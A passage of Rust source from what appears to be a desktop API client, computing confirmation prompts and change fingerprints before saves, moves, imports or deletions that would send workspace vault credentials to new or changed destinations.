        format!("Destination: {}", first.after.1.destination)
    } else {
        let mut each: Vec<String> = destinations.iter().map(|(d, members)| format!("{d} ({})", sent_with(members))).collect();
        match (each.is_empty(), kept.len()) {
            (true, n) => format!("Destinations: unchanged ({})", kept_contexts_line(n)),
            (false, 0) => format!("Destinations ({}):\n• {}", each.len(), each.join("\n• ")),
            (false, n) => {
                let count = each.len();
                each.push(kept_contexts_line(n));
                format!("New or changed destinations ({count}):\n• {}", each.join("\n• "))
            }
        }
    };
    let message = format!(
        "{heading}\n\n{subject} would use credentials or secret values from the workspace “{}”{how}:\n• {}\n\nOnly continue if {who} yourself.",
        shown(&first.ws_name),
        lines.join("\n• "),
    );
    let fingerprint = ConfirmFingerprint(affected.iter().map(Affected::key).collect());
    Ok(Some(ConfirmPlan { prompt: Prompt { title, message, ok }, fingerprint }))
}

fn plan_request_create(snap: &WorkspaceSnapshot, folder: Option<Id>, name: &str, spec: &RequestSpec) -> R<Option<ConfirmPlan>> {
    if is_blank_placeholder(spec) {
        return Ok(None);
    }
    let Some(ws) = snap.workspace.as_ref() else {
        return Ok(None);
    };
    let mut affected = Vec::new();
    for (choice, env_id, env_name) in snap.reachable_envs(folder) {
        let Some(ctx) = snap.build_context(None, folder, spec, choice) else {
            continue;
        };
        if !carries_vault_authority(&ctx) {
            continue;
        }
        affected.push(Affected {
            ws_id: snap.ws_id,
            ws_name: ws.name.clone(),
            req_id: None,
            req_name: name.to_string(),
            env_id,
            env_name,
            before: None,
            after: (Binding::of(&ctx), Facts::of(&ctx)),
        });
    }
    let subject = format!("Saving the new request “{}”", shown(name));
    build_request_plan("Save request with workspace credentials?", "Save request", subject, "you made this request", affected)
}

fn plan_request_save(snap: &WorkspaceSnapshot, stored: &RequestDefinition, updated: &RequestDefinition) -> R<Option<ConfirmPlan>> {
    if stored.spec == updated.spec {
        return Ok(None);
    }
    let Some(ws) = snap.workspace.as_ref() else {
        return Ok(None);
    };
    let mut affected = Vec::new();
    for (choice, env_id, env_name) in snap.reachable_envs(stored.folder_id) {
        let Some(after_ctx) = snap.build_context(Some(stored.meta.id), stored.folder_id, &updated.spec, choice) else {
            continue;
        };
        if !carries_vault_authority(&after_ctx) {
            continue;
        }
        let after_binding = Binding::of(&after_ctx);
        let before_ctx = snap.build_context(Some(stored.meta.id), stored.folder_id, &stored.spec, choice);
        let before = before_ctx.as_ref().filter(|c| carries_vault_authority(c)).map(|c| (Binding::of(c), Facts::of(c)));
        if before.as_ref().is_some_and(|(b, _)| after_binding.matches(b)) {
            continue;
        }
        affected.push(Affected {
            ws_id: snap.ws_id,
            ws_name: ws.name.clone(),
            req_id: Some(stored.meta.id),
            req_name: updated.name.clone(),
            env_id,
            env_name,
            before,
            after: (after_binding, Facts::of(&after_ctx)),
        });
    }
    let subject = format!("Saving changes to the request “{}”", shown(&updated.name));
    build_request_plan("Save changes using workspace credentials?", "Save changes", subject, "you made these changes", affected)
}

fn collect_scope_affected(
    before_snap: &WorkspaceSnapshot,
    after_snap: &WorkspaceSnapshot,
    mut include_request: impl FnMut(&RequestDefinition) -> bool,
    mut include_context: impl FnMut(&ExecutionContext) -> bool,
) -> Vec<Affected> {
    let Some(ws) = after_snap.workspace.as_ref() else {
        return Vec::new();
    };
    let mut affected = Vec::new();
    for req in &before_snap.requests {
        if !include_request(req) {
            continue;
        }
        // Where the request sits after the mutation (a move changes it); one
        // the mutation deletes (a reimport can) sends nothing any more.
        let Some(moved) = after_snap.request(req.meta.id) else {
            continue;
        };
        for (choice, env_id, env_name) in after_snap.reachable_envs(moved.folder_id) {
            let Some(after_ctx) = after_snap.build_context(Some(req.meta.id), moved.folder_id, &moved.spec, choice) else {
                continue;
            };
            if !include_context(&after_ctx) {
                continue;
            }
            if !carries_vault_authority(&after_ctx) {
                continue;
            }
            if is_blank_placeholder(&moved.spec) && !has_oauth(&after_ctx.effective_auth().1) {
                continue;
            }
            let after_binding = Binding::of(&after_ctx);
            let after_facts = Facts::of(&after_ctx);
            let before_ctx = before_snap.build_context(Some(req.meta.id), req.folder_id, &req.spec, choice);
            let before = before_ctx.as_ref().filter(|c| carries_vault_authority(c)).map(|c| (Binding::of(c), Facts::of(c)));
            // Unchanged: the same binding, and the same gateway lookups a
            // response can start.
            if before.as_ref().is_some_and(|(b, f)| after_binding.matches_under_scope_mutation(b) && f.lookup == after_facts.lookup) {
                continue;
            }
            affected.push(Affected {
                ws_id: after_snap.ws_id,
                ws_name: ws.name.clone(),
                req_id: Some(req.meta.id),
                req_name: req.name.clone(),
                env_id,
                env_name,
                before,
                after: (after_binding, after_facts),
            });
        }
    }
    // A request the mutation adds (a reimport adds the source's new
    // operations) establishes a binding, unless a request saved before
    // already has the very same one: then the vault-backed authority it
    // carries goes nowhere it did not go already.
    let mut added = Vec::new();
    for req in &after_snap.requests {
        if before_snap.request(req.meta.id).is_some() || !include_request(req) {
            continue;
        }
        for (choice, env_id, env_name) in after_snap.reachable_envs(req.folder_id) {
            let Some(after_ctx) = after_snap.build_context(Some(req.meta.id), req.folder_id, &req.spec, choice) else {
                continue;
            };
            if !include_context(&after_ctx) || !carries_vault_authority(&after_ctx) {
                continue;
            }
            if is_blank_placeholder(&req.spec) && !has_oauth(&after_ctx.effective_auth().1) {
                continue;
            }
            added.push(Affected {
                ws_id: after_snap.ws_id,
                ws_name: ws.name.clone(),
                req_id: Some(req.meta.id),
                req_name: req.name.clone(),
                env_id,
                env_name,
                before: None,
                after: (Binding::of(&after_ctx), Facts::of(&after_ctx)),
            });
        }
    }
    if !added.is_empty() {
        before_snap.drop_known(&mut added);
        affected.extend(added);
    }
    affected
}

fn plan_workspace_save(before_snap: &WorkspaceSnapshot, workspace: &Workspace) -> R<Option<ConfirmPlan>> {
    if let Some(stored) = &before_snap.workspace
        && stored.settings == workspace.settings
        && stored.variables == workspace.variables
        && stored.auth == workspace.auth
        && stored.active_environment_id == workspace.active_environment_id
    {
        return Ok(None);
    }
    let after_snap = before_snap.with_workspace(workspace.clone());
    let affected = collect_scope_affected(before_snap, &after_snap, |_| true, |_| true);
    let subject = format!("Saving changes to the workspace “{}”", shown(&workspace.name));
    build_scope_plan("Save workspace changes?", subject, affected)
}

fn normalize_folder_in_place(stored: Option<&Folder>, mut folder: Folder) -> Folder {
    if let Some(stored) = stored {
        folder.parent_id = stored.parent_id;
        folder.import_root = stored.import_root;
        folder.import_environment_ids = stored.import_environment_ids.clone();
        folder.use_workspace_scope = stored.use_workspace_scope;
    } else {
        folder.import_root = false;
        folder.import_environment_ids.clear();
        folder.use_workspace_scope = false;
    }
    folder
}

fn plan_folder_save(before_snap: &WorkspaceSnapshot, stored: Option<&Folder>, folder: &Folder) -> R<Option<ConfirmPlan>> {
    let effective = normalize_folder_in_place(stored, folder.clone());
    if let Some(stored) = stored
        && stored.settings == effective.settings
        && stored.variables == effective.variables
        && stored.auth == effective.auth
    {
        return Ok(None);
    }
    let fid = effective.meta.id;
    let after_snap = before_snap.with_folder(effective.clone());
    let affected = collect_scope_affected(before_snap, &after_snap, |req| before_snap.has_ancestor(req.folder_id, fid), |_| true);
    let subject = format!("Saving changes to the folder “{}”", shown(&effective.name));
    build_scope_plan("Save folder changes?", subject, affected)
}

/// What adding the new environment `env` lets a saved request of
/// `before_snap` do with vault-backed authority that it cannot do today
/// (`after_snap` is `before_snap` with `env`): its binding when sent with
/// `env`, unless that is the binding it has today with the active
/// environment or with none. Both of those are choices every save compares
/// ([`WorkspaceSnapshot::reachable_envs`]), so an environment that defines
/// nothing such a request uses is not asked about, while one whose own
/// variables send it elsewhere, or with something else, is.
fn new_environment_affected(before_snap: &WorkspaceSnapshot, after_snap: &WorkspaceSnapshot, env: &Environment) -> Vec<Affected> {
    let Some(ws) = after_snap.workspace.as_ref() else {
        return Vec::new();
    };
    let env_id = env.meta.id;
    let mut affected = Vec::new();
    for req in &before_snap.requests {
        if !after_snap.env_in_scope(req.folder_id, env_id) {
            continue;
        }
        let Some(after_ctx) = after_snap.build_context(Some(req.meta.id), req.folder_id, &req.spec, EnvChoice::Explicit(env_id)) else {
            continue;
        };
        if !carries_vault_authority(&after_ctx) {
            continue;
        }
        if is_blank_placeholder(&req.spec) && !has_oauth(&after_ctx.effective_auth().1) {
            continue;
        }
        let after_binding = Binding::of(&after_ctx);
        let after_facts = Facts::of(&after_ctx);
        let today = |choice: EnvChoice| {
            before_snap
                .build_context(Some(req.meta.id), req.folder_id, &req.spec, choice)
                .filter(carries_vault_authority)
                .map(|c| (Binding::of(&c), Facts::of(&c)))
        };
        let (active, none) = (today(EnvChoice::Active), today(EnvChoice::None));
        let known = |seen: &Option<(Binding, Facts)>| {
            seen.as_ref().is_some_and(|(b, f)| after_binding.matches_under_scope_mutation(b) && f.lookup == after_facts.lookup)
        };
        if known(&active) || known(&none) {
            continue;
        }
        affected.push(Affected {
            ws_id: after_snap.ws_id,
            ws_name: ws.name.clone(),
            req_id: Some(req.meta.id),
            req_name: req.name.clone(),
            env_id: Some(env_id),
            env_name: Some(env.name.clone()),
            before: active.or(none),
            after: (after_binding, after_facts),
        });
    }
    affected
}

fn plan_environment_save(
    before_snap: &WorkspaceSnapshot,
    stored: Option<&Environment>,
    environment: &Environment,
) -> R<Option<ConfirmPlan>> {
    match stored {
        Some(prev) if prev.variables == environment.variables => return Ok(None),
        // A new environment with no enabled variable resolves what no
        // environment does, which every save already compares.
        None if environment.variables.iter().all(|v| !v.enabled) => return Ok(None),
        _ => {}
    }
    let Some(ws) = before_snap.workspace.as_ref() else {
        return Ok(None);
    };
    let after_snap = before_snap.with_environment(environment.clone());
    if stored.is_none() {
        let affected = new_environment_affected(before_snap, &after_snap, environment);
        let subject = format!("Saving the new environment “{}”", shown(&environment.name));
        return build_scope_plan("Save new environment?", subject, affected);
    }
    let env_id = environment.meta.id;
    let before_choice = EnvChoice::Explicit(env_id);
    let mut affected = Vec::new();
    for req in &before_snap.requests {
        if !before_snap.env_in_scope(req.folder_id, env_id) {
            continue;
        }
        let Some(after_ctx) = after_snap.build_context(Some(req.meta.id), req.folder_id, &req.spec, EnvChoice::Explicit(env_id)) else {
            continue;
        };
        if !carries_vault_authority(&after_ctx) {
            continue;
        }
        if is_blank_placeholder(&req.spec) && !has_oauth(&after_ctx.effective_auth().1) {
            continue;
        }
        let after_binding = Binding::of(&after_ctx);
        let before_ctx = before_snap.build_context(Some(req.meta.id), req.folder_id, &req.spec, before_choice);
        let before = before_ctx.as_ref().filter(|c| carries_vault_authority(c)).map(|c| (Binding::of(c), Facts::of(c)));
        if before.as_ref().is_some_and(|(b, _)| after_binding.matches_under_scope_mutation(b)) {
            continue;
        }
        affected.push(Affected {
            ws_id: before_snap.ws_id,
            ws_name: ws.name.clone(),
            req_id: Some(req.meta.id),
            req_name: req.name.clone(),
            env_id: Some(env_id),
            env_name: Some(environment.name.clone()),
            before,
            after: (after_binding, Facts::of(&after_ctx)),
        });
    }
    let subject = format!("Saving changes to the environment “{}”", shown(&environment.name));
    build_scope_plan("Save environment changes?", subject, affected)
}

fn context_selects_tls(ctx: &ExecutionContext, tls_id: Id) -> bool {
    let settings = anvil_engine::settings::resolve(&ctx.settings_layers);
    if settings.tls_profile_id == Some(tls_id) {
        return true;
    }
    settings
        .proxy_profile_id
        .and_then(|pid| ctx.proxy_profiles.iter().find(|p| p.id == pid))
        .is_some_and(|proxy| proxy.tls_profile_id == Some(tls_id))
}

fn context_selects_proxy(ctx: &ExecutionContext, proxy_id: Id) -> bool {
    anvil_engine::settings::resolve(&ctx.settings_layers).proxy_profile_id == Some(proxy_id)
}

fn plan_tls_profile_save(before_snap: &WorkspaceSnapshot, stored: Option<&TlsProfile>, profile: &TlsProfile) -> R<Option<ConfirmPlan>> {
    if let Some(prev) = stored
        && TlsBinding::of(prev) == TlsBinding::of(profile)
    {
        return Ok(None);
    }
    let tid = profile.id;
    let after_snap = before_snap.with_tls_profile(profile.clone());
    let affected = collect_scope_affected(before_snap, &after_snap, |_| true, |ctx| context_selects_tls(ctx, tid));
    let subject = format!("Saving changes to the TLS profile “{}”", shown(&profile.name));
    build_scope_plan("Save TLS profile changes?", subject, affected)
}

fn plan_proxy_profile_save(
    before_snap: &WorkspaceSnapshot,
    stored: Option<&ProxyProfile>,
    profile: &ProxyProfile,
) -> R<Option<ConfirmPlan>> {
    if let Some(prev) = stored
        && ProxyBinding::of(prev) == ProxyBinding::of(profile)
    {
        return Ok(None);
    }
    let pid = profile.id;
    let after_snap = before_snap.with_proxy_profile(profile.clone());
    let affected = collect_scope_affected(before_snap, &after_snap, |_| true, |ctx| context_selects_proxy(ctx, pid));
    let subject = format!("Saving changes to the proxy profile “{}”", shown(&profile.name));
    build_scope_plan("Save proxy profile changes?", subject, affected)
}

fn plan_app_defaults_save(app: &App, defaults: &SettingsOverrides) -> R<Option<ConfirmPlan>> {
    let mut workspaces = app.workspaces().map_err(e)?;
    workspaces.sort_by_key(|w| w.meta.id);
    let mut affected = Vec::new();
    for ws in workspaces {
        let before_snap = WorkspaceSnapshot::load(app, &ws.meta.id)?;
        let after_snap = before_snap.with_app_defaults(defaults.clone());
        affected.extend(collect_scope_affected(&before_snap, &after_snap, |_| true, |_| true));
    }
    let subject = format!("Saving default connection settings for the profile “{}”", shown(&app.header.display_name));
    build_scope_plan("Save default connection settings?", subject, affected)
}

/// `folder` of `snap` as a move's question names it.
fn folder_label(snap: &WorkspaceSnapshot, folder: Option<Id>) -> String {
    match folder.and_then(|fid| snap.folders.iter().find(|f| f.meta.id == fid)) {
        Some(f) => format!("the folder “{}”", shown(&f.name)),
        None => "the top level of the workspace".to_string(),
    }
}

/// `plan` with `ok` as the label of the button that goes ahead.
fn with_ok(mut plan: ConfirmPlan, ok: &'static str) -> ConfirmPlan {
    plan.prompt.ok = ok;
    plan
}

/// The question for moving the saved request `stored` into `folder`, when
/// that establishes or alters what it does with vault-backed authority: the
/// variables, auth, DNS overrides, TLS and proxy profiles and gateway
/// lookups it gets from its folders ([`collect_scope_affected`]). A move
/// that changes none of them is not asked about.
fn plan_request_move(snap: &WorkspaceSnapshot, stored: &RequestDefinition, folder: Option<Id>) -> R<Option<ConfirmPlan>> {
    if stored.folder_id == folder {
        return Ok(None);
    }
    let mut moved = stored.clone();
    moved.folder_id = folder;
    let after_snap = snap.with_request(moved);
    let id = stored.meta.id;
    let affected = collect_scope_affected(snap, &after_snap, |req| req.meta.id == id, |_| true);
    let subject = format!("Moving the request “{}” to {}", shown(&stored.name), folder_label(snap, folder));
    Ok(build_scope_plan("Move request?", subject, affected)?.map(|plan| with_ok(plan, "Move")))
}

/// The question for moving the folder `stored` under `parent`, as
/// [`plan_request_move`] asks for each request in it.
fn plan_folder_move(snap: &WorkspaceSnapshot, stored: &Folder, parent: Option<Id>) -> R<Option<ConfirmPlan>> {
    if stored.parent_id == parent {
        return Ok(None);
    }
    let mut moved = stored.clone();
    moved.parent_id = parent;
    let after_snap = snap.with_folder(moved);
    let fid = stored.meta.id;
    let affected = collect_scope_affected(snap, &after_snap, |req| snap.has_ancestor(req.folder_id, fid), |_| true);
    let subject = format!("Moving the folder “{}” and everything in it to {}", shown(&stored.name), folder_label(snap, parent));
    Ok(build_scope_plan("Move folder?", subject, affected)?.map(|plan| with_ok(plan, "Move")))
}

/// The question for deleting the environment `env`, when that establishes or
/// alters what a saved request does with vault-backed authority. Only the
/// active environment's delete can: it leaves the workspace with none, so
/// each request then resolves its variables from the workspace and its
/// folders alone, while a request sent with another environment named
/// explicitly keeps it. Deleting any other environment is not asked about.
fn plan_environment_delete(before_snap: &WorkspaceSnapshot, env: &Environment) -> R<Option<ConfirmPlan>> {
    let mut after_snap = before_snap.clone();
    after_snap.environments.retain(|x| x.meta.id != env.meta.id);
    if let Some(ws) = after_snap.workspace.as_mut()
        && ws.active_environment_id == Some(env.meta.id)
    {
        ws.active_environment_id = None;
    }
    let affected = collect_scope_affected(before_snap, &after_snap, |_| true, |_| true);
    let subject = format!("Deleting the active environment “{}”", shown(&env.name));
    Ok(build_scope_plan("Delete environment?", subject, affected)?.map(|plan| with_ok(plan, "Delete")))
}

/// The question for isolating the import root `root` from its workspace
/// again, when that establishes or alters what a request in it does with
/// vault-backed authority: its requests stop resolving the workspace's
/// variables, auth and environments outside the import's own, so variables
/// of the root and its folders that those shadowed decide instead.
fn plan_import_root_isolation(before_snap: &WorkspaceSnapshot, root: Id) -> R<Option<ConfirmPlan>> {
    let Some(stored) = before_snap.folders.iter().find(|f| f.meta.id == root) else {
        return Ok(None);
    };
    let mut sealed = stored.clone();
    sealed.use_workspace_scope = false;
    let subject = format!("Isolating the imported collection “{}” from its workspace", shown(&stored.name));
    let after_snap = before_snap.with_folder(sealed);
    let affected = collect_scope_affected(before_snap, &after_snap, |req| before_snap.has_ancestor(req.folder_id, root), |_| true);
    Ok(build_scope_plan("Isolate imported collection?", subject, affected)?.map(|plan| with_ok(plan, "Isolate")))
}

/// The question for applying the prepared reimport `prepared` with
/// `decisions`, when what it writes ([`ReimportOutcome`]: request URLs and
/// specs, folders, the import's variables, auth and settings, its
/// environments) establishes or alters what a saved request does with
/// vault-backed authority, auth the user put on the imported requests
/// included. A reimport that changes none of it is not asked about.
fn plan_spec_reimport(app: &App, prepared: &PreparedSpecReimport, decisions: &ReimportApproval) -> R<Option<ConfirmPlan>> {
    let outcome = app.spec_reimport_outcome(prepared, decisions).map_err(e)?;
    let before_snap = WorkspaceSnapshot::load(app, &outcome.workspace_id)?;
    let after_snap = before_snap.with_reimport(&outcome);
    let affected = collect_scope_affected(&before_snap, &after_snap, |_| true, |_| true);
    let subject = match outcome.root_folder_id.and_then(|root| before_snap.folders.iter().find(|f| f.meta.id == root)) {
        Some(root) => format!("Reimporting the imported collection “{}”", shown(&root.name)),
        None => "Reimporting this workspace's source".to_string(),
    };
    Ok(build_scope_plan("Apply reimport?", subject, affected)?.map(|plan| with_ok(plan, "Reimport")))
}

/// The question for applying the prepared import `prepared`, when it lands
/// in an existing workspace and an environment it adds there lets a saved
/// request do with vault-backed authority what it cannot do today
/// ([`new_environment_affected`]): a saved request outside a sealed import
/// root can be sent with any environment of its workspace. The import's own
/// folders and requests sit under a new import root that no saved request is
/// in, so only its environments can change what a saved request resolves.
/// An import into a new workspace, and one whose environments define nothing
/// such a request uses, is not asked about.
fn plan_spec_import(app: &App, prepared: &PreparedSpecImport) -> R<Option<ConfirmPlan>> {
    let Some((ws_id, environments)) = prepared.added_environments() else {
        return Ok(None);
    };
    if environments.iter().all(|env| env.variables.iter().all(|v| !v.enabled)) {
        return Ok(None);
    }
    let before_snap = WorkspaceSnapshot::load(app, &ws_id)?;
    let mut after_snap = before_snap.clone();
    after_snap.environments.extend(environments.iter().cloned());
    after_snap.environments.sort_by_key(|env| env.meta.id);
    let mut affected = Vec::new();
    for env in &environments {
        affected.extend(new_environment_affected(&before_snap, &after_snap, env));
    }
    let subject = format!("Importing “{}” with its environments into this workspace", shown(&prepared.title()));
    Ok(build_scope_plan("Import with environments?", subject, affected)?.map(|plan| with_ok(plan, "Import")))
}

fn validate_request_create_target(app: &App, snap: &WorkspaceSnapshot, folder: Option<Id>) -> R<()> {
    if snap.workspace.is_none() {
        return Err(e(AppError::NotFound("workspace".into())));
    }
    if let Some(fid) = folder
        && !snap.folders.iter().any(|f| f.meta.id == fid)
    {
        let existing: Option<Folder> = app.store.get(kind::FOLDER, &fid).map_err(|err| e(err.into()))?;
        return match existing {
            Some(_) => Err(e(AppError::Invalid("folder belongs to another workspace".into()))),
            None => Err(e(AppError::NotFound("folder".into()))),
        };
    }
    Ok(())
}

/// Create a request in `ws` (optionally in `folder`). Requires native
/// confirmation when the new request carries vault-backed authority (including
/// when created outside an isolated import root where it gains workspace-scope
/// authority). Blank placeholder requests and non-vault requests do not prompt.
pub(crate) async fn create_request(
    st: &DesktopState,
    presence: &impl Presence,
    ws: Id,
    folder: Option<Id>,
    name: String,
    spec: RequestSpec,
) -> R<RequestDefinition> {
    let seen = st.epoch();
    let app = st.app()?;
    refuse_linked_files(&spec).map_err(e)?;

    let persistence = st.persistence.clone();
    let app_check = app.clone();
    let name_check = name.clone();
    let spec_check = spec.clone();
    let step = off(move || {
        let _guard = persistence.lock();
        let snap = WorkspaceSnapshot::load(&app_check, &ws)?;
        validate_request_create_target(&app_check, &snap, folder)?;
        if let Some(plan) = plan_request_create(&snap, folder, &name_check, &spec_check)? {
            return Ok(Step::NeedsConfirm(plan));
        }
        let created = app_check.create_request(&ws, folder, &name_check, spec_check).map_err(e)?;
        Ok(Step::Done(created))
    })
    .await?;

    let plan = match step {
        Step::Done(created) => return Ok(created),
        Step::NeedsConfirm(plan) => plan,
    };

    let confirmed = confirm(st, presence, plan.prompt).await?;
    if confirmed != seen {
        return Err("LOCKED".into());
    }
    let app = fenced(st, seen)?;
    let persistence = st.persistence.clone();
    let expected = plan.fingerprint;
    off(move || {
        let _guard = persistence.lock();
        let snap = WorkspaceSnapshot::load(&app, &ws)?;
        validate_request_create_target(&app, &snap, folder)?;
        if let Some(again) = plan_request_create(&snap, folder, &name, &spec)?
            && again.fingerprint != expected
        {
            return Err(CHANGED_MEANWHILE.into());
        }
        app.create_request(&ws, folder, &name, spec).map_err(e)
    })
    .await
}

/// Save a stored request. Requires native confirmation when the save
/// establishes vault-backed authority or alters its vault-authority [`Binding`].
pub(crate) async fn save_request(st: &DesktopState, presence: &impl Presence, request: RequestDefinition) -> R<RequestDefinition> {
    let seen = st.epoch();
    let app = st.app()?;
    refuse_linked_files(&request.spec).map_err(e)?;

    let persistence = st.persistence.clone();
    let app_check = app.clone();
    let req_check = request.clone();
    let step = off(move || {
        let _guard = persistence.lock();
        let Some(stored) = app_check.store.get::<RequestDefinition>(kind::REQUEST, &req_check.meta.id).map_err(|err| e(err.into()))? else {
            return Err(e(AppError::NotFound("request (it was deleted)".into())));
        };
        if req_check.workspace_id != stored.workspace_id {
            return Err(e(AppError::Store(StoreError::Ownership)));
        }
        if req_check.spec != stored.spec {
            let snap = WorkspaceSnapshot::load(&app_check, &stored.workspace_id)?;
            if let Some(plan) = plan_request_save(&snap, &stored, &req_check)? {
                return Ok(Step::NeedsConfirm(plan));
            }
        }
        let saved = app_check.save_request(req_check).map_err(e)?;
        Ok(Step::Done(saved))
    })
    .await?;

    let plan = match step {
        Step::Done(saved) => return Ok(saved),
        Step::NeedsConfirm(plan) => plan,
    };

    let confirmed = confirm(st, presence, plan.prompt).await?;
    if confirmed != seen {
        return Err("LOCKED".into());
    }
    let app = fenced(st, seen)?;
    let persistence = st.persistence.clone();
    let expected = plan.fingerprint;
    off(move || {
        let _guard = persistence.lock();
        let Some(stored) = app.store.get::<RequestDefinition>(kind::REQUEST, &request.meta.id).map_err(|err| e(err.into()))? else {
            return Err(e(AppError::NotFound("request (it was deleted)".into())));
        };
        if request.workspace_id != stored.workspace_id {
            return Err(e(AppError::Store(StoreError::Ownership)));
        }
        let snap = WorkspaceSnapshot::load(&app, &stored.workspace_id)?;
        if let Some(again) = plan_request_save(&snap, &stored, &request)?
            && again.fingerprint != expected
        {
            return Err(CHANGED_MEANWHILE.into());
        }
        app.save_request(request).map_err(e)
    })
    .await
}

/// Save a workspace. Requires native confirmation when the save establishes
/// or alters any saved request's vault-authority [`Binding`].
pub(crate) async fn save_workspace(st: &DesktopState, presence: &impl Presence, workspace: Workspace) -> R<Workspace> {
    let seen = st.epoch();
    let app = st.app()?;

    let persistence = st.persistence.clone();
    let app_check = app.clone();
    let ws_check = workspace.clone();
    let step = off(move || {
        let _guard = persistence.lock();
        let snap = WorkspaceSnapshot::load(&app_check, &ws_check.meta.id)?;
        if let Some(plan) = plan_workspace_save(&snap, &ws_check)? {
            return Ok(Step::NeedsConfirm(plan));
        }
        let saved = app_check.save_workspace(ws_check).map_err(e)?;
        Ok(Step::Done(saved))
    })
    .await?;

    let plan = match step {
        Step::Done(saved) => return Ok(saved),
        Step::NeedsConfirm(plan) => plan,
    };

    let confirmed = confirm(st, presence, plan.prompt).await?;
    if confirmed != seen {
        return Err("LOCKED".into());
    }
    let app = fenced(st, seen)?;
    let persistence = st.persistence.clone();
    let expected = plan.fingerprint;
    off(move || {
        let _guard = persistence.lock();
        let snap = WorkspaceSnapshot::load(&app, &workspace.meta.id)?;
        if let Some(again) = plan_workspace_save(&snap, &workspace)?
            && again.fingerprint != expected
        {
            return Err(CHANGED_MEANWHILE.into());
        }
        app.save_workspace(workspace).map_err(e)
    })
    .await
}

/// Save a folder in place. Requires native confirmation when the save
/// establishes or alters any descendant request's vault-authority [`Binding`].
pub(crate) async fn save_folder(st: &DesktopState, presence: &impl Presence, folder: Folder) -> R<Folder> {
    let seen = st.epoch();
    let app = st.app()?;

    let persistence = st.persistence.clone();
    let app_check = app.clone();
    let folder_check = folder.clone();
    let step = off(move || {
        let _guard = persistence.lock();
        let stored: Option<Folder> = app_check.store.get(kind::FOLDER, &folder_check.meta.id).map_err(|err| e(err.into()))?;
        if let Some(prev) = &stored
            && prev.workspace_id != folder_check.workspace_id
        {
            return Err(e(AppError::Store(StoreError::Ownership)));
        }
        let snap = WorkspaceSnapshot::load(&app_check, &folder_check.workspace_id)?;
        if let Some(plan) = plan_folder_save(&snap, stored.as_ref(), &folder_check)? {
            return Ok(Step::NeedsConfirm(plan));
        }
        let saved = app_check.save_folder_in_place(folder_check).map_err(e)?;
        Ok(Step::Done(saved))
    })
    .await?;

    let plan = match step {
        Step::Done(saved) => return Ok(saved),
        Step::NeedsConfirm(plan) => plan,
    };

    let confirmed = confirm(st, presence, plan.prompt).await?;
    if confirmed != seen {
        return Err("LOCKED".into());
    }
    let app = fenced(st, seen)?;
    let persistence = st.persistence.clone();
    let expected = plan.fingerprint;
    off(move || {
        let _guard = persistence.lock();
        let stored: Option<Folder> = app.store.get(kind::FOLDER, &folder.meta.id).map_err(|err| e(err.into()))?;
        if let Some(prev) = &stored
            && prev.workspace_id != folder.workspace_id
        {
            return Err(e(AppError::Store(StoreError::Ownership)));
        }
        let snap = WorkspaceSnapshot::load(&app, &folder.workspace_id)?;
        if let Some(again) = plan_folder_save(&snap, stored.as_ref(), &folder)?
            && again.fingerprint != expected
        {
            return Err(CHANGED_MEANWHILE.into());
        }
        app.save_folder_in_place(folder).map_err(e)
    })
    .await
}

/// Save an environment. Requires native confirmation when the save establishes
/// or alters any in-scope request's vault-authority [`Binding`] (whether or
/// not this environment is currently active).
pub(crate) async fn save_environment(st: &DesktopState, presence: &impl Presence, environment: Environment) -> R<Environment> {
    let seen = st.epoch();
    let app = st.app()?;

    let persistence = st.persistence.clone();
    let app_check = app.clone();
    let env_check = environment.clone();
    let step = off(move || {
        let _guard = persistence.lock();
        let stored: Option<Environment> = app_check.store.get(kind::ENVIRONMENT, &env_check.meta.id).map_err(|err| e(err.into()))?;
        if let Some(prev) = &stored
            && prev.workspace_id != env_check.workspace_id
        {
            return Err(e(AppError::Store(StoreError::Ownership)));
        }
        let snap = WorkspaceSnapshot::load(&app_check, &env_check.workspace_id)?;
        if let Some(plan) = plan_environment_save(&snap, stored.as_ref(), &env_check)? {
            return Ok(Step::NeedsConfirm(plan));
        }
        let saved = app_check.save_environment(env_check).map_err(e)?;
        Ok(Step::Done(saved))
    })
    .await?;

    let plan = match step {
        Step::Done(saved) => return Ok(saved),
        Step::NeedsConfirm(plan) => plan,
    };

    let confirmed = confirm(st, presence, plan.prompt).await?;
    if confirmed != seen {
        return Err("LOCKED".into());
    }
    let app = fenced(st, seen)?;
    let persistence = st.persistence.clone();
    let expected = plan.fingerprint;
    off(move || {
        let _guard = persistence.lock();
        let stored: Option<Environment> = app.store.get(kind::ENVIRONMENT, &environment.meta.id).map_err(|err| e(err.into()))?;
        if let Some(prev) = &stored
            && prev.workspace_id != environment.workspace_id
        {
            return Err(e(AppError::Store(StoreError::Ownership)));
        }
        let snap = WorkspaceSnapshot::load(&app, &environment.workspace_id)?;
        if let Some(again) = plan_environment_save(&snap, stored.as_ref(), &environment)?
            && again.fingerprint != expected
        {
            return Err(CHANGED_MEANWHILE.into());
        }
        app.save_environment(environment).map_err(e)
    })
    .await
}

/// Save a TLS profile. Requires native confirmation when the save establishes
/// or alters any selecting request's vault-authority [`Binding`].
pub(crate) async fn save_tls_profile(st: &DesktopState, presence: &impl Presence, profile: TlsProfile) -> R<TlsProfile> {
    let seen = st.epoch();
    let app = st.app()?;

    let persistence = st.persistence.clone();
    let app_check = app.clone();
    let profile_check = profile.clone();
    let step = off(move || {
        let _guard = persistence.lock();
        let stored: Option<TlsProfile> = app_check.store.get(kind::TLS_PROFILE, &profile_check.id).map_err(|err| e(err.into()))?;
        if let Some(prev) = &stored
            && prev.workspace_id != profile_check.workspace_id
        {
            return Err(e(AppError::Store(StoreError::Ownership)));
        }
        let snap = WorkspaceSnapshot::load(&app_check, &profile_check.workspace_id)?;
        if let Some(plan) = plan_tls_profile_save(&snap, stored.as_ref(), &profile_check)? {
            return Ok(Step::NeedsConfirm(plan));
        }
        let saved = app_check.save_tls_profile(profile_check).map_err(e)?;
        Ok(Step::Done(saved))
    })
    .await?;

    let plan = match step {
        Step::Done(saved) => return Ok(saved),
        Step::NeedsConfirm(plan) => plan,
    };

    let confirmed = confirm(st, presence, plan.prompt).await?;
    if confirmed != seen {
        return Err("LOCKED".into());
    }
    let app = fenced(st, seen)?;
    let persistence = st.persistence.clone();
    let expected = plan.fingerprint;
    off(move || {
        let _guard = persistence.lock();
        let stored: Option<TlsProfile> = app.store.get(kind::TLS_PROFILE, &profile.id).map_err(|err| e(err.into()))?;
        if let Some(prev) = &stored
            && prev.workspace_id != profile.workspace_id
        {
            return Err(e(AppError::Store(StoreError::Ownership)));
        }
        let snap = WorkspaceSnapshot::load(&app, &profile.workspace_id)?;
